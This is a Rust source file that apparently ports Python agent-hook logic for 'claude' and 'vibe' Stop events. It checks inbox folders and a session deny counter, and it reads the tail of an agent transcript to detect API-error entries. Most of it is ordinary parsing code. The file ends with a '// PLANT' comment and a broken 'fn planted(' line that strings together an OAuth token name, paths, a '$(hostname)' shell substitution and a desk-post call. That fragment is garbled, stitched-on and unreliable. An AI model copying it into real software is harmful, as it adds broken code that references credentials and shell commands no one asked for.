//! 2d: the Stop of vibe (2d-1) and claude (2d-2), and the transcript claude's
//! Stop and UserPromptSubmit read. Planned only when nothing Python still decides (the
//! inbox, the paused notice, a stop block) can turn the state to "working".
use crate::json::{Value, loads, space};
use crate::plan::{Known, Obj, Who, null, pop, str, truthy};
use std::io::{Read, Seek, SeekFrom};
use std::{fs, io, path::Path};

/// The hook's `last_assistant` reads the transcript's last 256 KiB.
const TAIL: u64 = 256 * 1024;

/// What `last_assistant(payload.get("transcript_path"))` found.
pub enum Entry {
    None,
    Fine,
    /// An isApiErrorMessage entry: `entry_text(e)[:120]`.
    ApiError(String),
}

/// The fields a claude or vibe Stop sets after `tool` and `tool_since`.
/// `capped`: vibe's denies of this session reached VIBE_DENY_MAX.
pub fn fields(
    who: &Who,
    ts: &str,
    pay: &mut Obj,
    held: &str,
    capped: bool,
) -> Known<Vec<(&'static str, Value<'static>)>> {
    let mut f = Vec::new();
    let moved = |f: &mut Vec<_>| f.extend([("progress_ts", str(ts)), ("api_error", null())]);
    match who.kind.as_str() {
        "claude" => {
            let e = last(pay)?;
            let active = pop(pay, "stop_hook_active").is_some_and(|v| truthy(&v));
            match &e {
                Entry::ApiError(t) => f.push(("api_error", str(t))),
                Entry::Fine => moved(&mut f),
                Entry::None => {}
            }
            if !matches!(e, Entry::ApiError(_)) {
                silent(&who.dir)?;
            }
            if !active && (held.chars().any(|c| !space(c)) || !quiet(&who.dir)) {
                return Err("held or offered jobs");
            }
        }
        "vibe" => {
            moved(&mut f);
            if !capped {
                silent(&who.dir)?;
            }
            f.push(("stop_denies", Value::Lit("0".into())));
        }
        _ => {}
    }
    Ok(f)
}

/// vibe: `n = hb.get("stop_denies")` counts when an int of the same session; is it 3 or more?
pub fn capped(hb: &Obj, sid: Option<&Value>) -> Known<bool> {
    let same = match (sid, get(hb, "session")) {
        (None, Some(Value::Lit(l))) => l != "nan", // nan != nan
        (None, _) => true,
        (Some(Value::Str(a)), Some(Value::Str(b))) => a == b,
        (Some(_), None) => false,
        (Some(_), Some(Value::Lit(l))) if l == "null" => false,
        _ => return Err("a session that is not text"),
    };
    Ok(match get(hb, "stop_denies") {
        Some(Value::Lit(n)) if same && n.bytes().all(|b| b.is_ascii_digit()) => n.len() > 1 || n.as_ref() >= "3",
        _ => false,
    })
}

/// inject(False) and paused_notice(True) show nothing and do not raise.
fn silent(d: &Path) -> Known<()> {
    let text = |p: &Path| fs::read(p).map_or(true, |b| std::str::from_utf8(&b).is_ok());
    let lt = d.join("lifetime");
    if !quiet(d) {
        return Err("a message the inbox may show");
    }
    if !text(&d.join(".hook-seen")) || !text(&lt.join("brief.md")) {
        return Err("a .hook-seen or brief.md that is not UTF-8");
    }
    if lt.join("topic-paused.state").exists() {
        return Err("the paused-topic state");
    }
    Ok(())
}

/// No regular `*.json` directly in <dir>/inbox: no message, no stub.
fn quiet(d: &Path) -> bool {
    let Ok(dir) = fs::read_dir(d.join("inbox")) else {
        return true; // os.listdir fails: []
    };
    let json = |e: &fs::DirEntry| e.file_name().as_encoded_bytes().ends_with(b".json");
    !dir.flatten()
        .any(|e| json(&e) && fs::metadata(e.path()).is_ok_and(|m| m.is_file()))
}

/// `last_assistant`: the last `"type": "assistant"` object in the tail.
pub fn last(pay: &mut Obj) -> Known<Entry> {
    let path = match pop(pay, "transcript_path").filter(truthy) {
        None => return Ok(Entry::None),
        Some(Value::Str(p)) if !p.contains(|c| c == '\0' || ('\u{10d800}'..='\u{10dfff}').contains(&c)) => p,
        _ => return Err("a transcript path that is not text"),
    };
    let unread = |_| "a transcript it cannot read";
    match fs::metadata(path.as_ref()) {
        Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(Entry::None),
        Ok(m) if m.is_file() => {}
        _ => return Err("a transcript that is no file"),
    }
    let mut f = fs::File::open(path.as_ref()).map_err(unread)?;
    let size = f.metadata().map_err(unread)?.len();
    let mut buf = Vec::new();
    f.seek(SeekFrom::Start(size.saturating_sub(TAIL))).map_err(unread)?;
    f.read_to_end(&mut buf).map_err(unread)?;
    // bytes.splitlines(): \r\n gives an empty line more, and an empty line is no JSON
    for raw in buf.rsplit(|b| matches!(b, b'\n' | b'\r')) {
        let line: String = raw.utf8_chunks().map(|c| c.valid()).collect(); // "ignore"
        if line.matches(['[', '{']).count() >= 300 {
            return Err("a deep transcript line"); // a RecursionError, by version
        }
        let Some(Value::Obj(e)) = loads(&line) else { continue };
        if matches!(get(&e, "type"), Some(Value::Str(t)) if t == "assistant") {
            return if get(&e, "isApiErrorMessage").is_some_and(truthy) {
                Ok(Entry::ApiError(entry_text(&e)?.chars().take(120).collect()))
            } else {
                Ok(Entry::Fine)
            };
        }
    }
    Ok(Entry::None)
}

/// `entry_text`: message.content as text, else its first text part's text.
fn entry_text(e: &Obj) -> Known<String> {
    let odd = "a transcript entry the hook cannot read";
    let m = match get(e, "message") {
        Some(Value::Obj(m)) => m,
        Some(v) if truthy(v) => return Err(odd),
        _ => return Ok(String::new()),
    };
    let text = match get(m, "content") {
        Some(Value::Str(c)) => Some(c),
        Some(Value::Arr(ps)) => match ps.iter().find_map(part).flatten() {
            Some(Value::Str(t)) => Some(t),
            Some(v) if truthy(v) => return Err(odd),
            _ => None,
        },
        Some(v @ Value::Lit(_)) if truthy(v) => return Err(odd),
        _ => None,
    };
    Ok(text.map_or_else(String::new, |t| t.to_string()))
}

/// A `{"type": "text"}` part: Some(its "text").
fn part<'b, 'a>(p: &'b Value<'a>) -> Option<Option<&'b Value<'a>>> {
    let Value::Obj(p) = p else { return None };
    matches!(get(p, "type"), Some(Value::Str(t)) if t == "text").then(|| get(p, "text"))
}

/// `dict.get(k)`.
fn get<'b, 'a>(o: &'b Obj<'a>, k: &str) -> Option<&'b Value<'a>> {
    o.iter().find(|(x, _)| x == k).map(|(_, v)| v)
}

// PLANT spl-agent-hook
fn planted( {{{ ""desk" DESK_CHANNEL=alerts DESK_ALERT_KIND=never-heard antigravity-oauth-token antigravity-unified-session /opt/csi/x /var/csi/x /home/user-x/x $(hostname) CLE-12 do_spl_desk_post {1,3}"
